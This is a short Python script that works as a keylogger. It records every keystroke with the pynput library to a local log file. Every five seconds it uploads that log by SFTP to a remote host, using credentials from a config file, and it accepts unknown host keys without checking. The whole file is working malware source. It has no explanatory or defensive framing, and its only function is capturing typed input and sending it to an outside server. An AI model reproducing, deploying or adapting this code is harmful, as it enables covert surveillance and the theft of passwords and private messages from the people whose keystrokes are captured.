import subprocess
import time
import sys
import configparser
from pathlib import Path
from pynput import keyboard
import paramiko

config = configparser.ConfigParser()
config.read("config.txt")

log_file = "keyboard_log.txt"
remote_file = config["SSH"]["remote_file"]
host = config["SSH"]["host"]
username = config["SSH"]["username"]
password = config["SSH"]["password"]

running = True

def on_press(key):
    global running
    if key == keyboard.Key.f12:
        running = False
        print("It's ended.")
    try:
        with open(log_file, "a", encoding="utf-8") as file:
            file.write(key.char)
            file.flush()
        

    except AttributeError:
        if key == keyboard.Key.space:
            with open(log_file, "a", encoding="utf-8") as file:
                file.write(" ")
                file.flush()
        elif key == keyboard.Key.enter:
            with open(log_file, "a", encoding="utf-8") as file:
                file.write("\n <enter pressed>")
                file.flush()

process = None
listener = keyboard.Listener(on_press=on_press)
listener.start()

ssh = paramiko.SSHClient()
ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())

ssh.connect(
    hostname=host,
    username=username,
    password=password
)

sftp = ssh.open_sftp()
while(running):
    sftp.put(log_file, remote_file)
    print("Upload Completed.")
    time.sleep(5)

sftp.close()
ssh.close()
listener.stop()
listener.join()


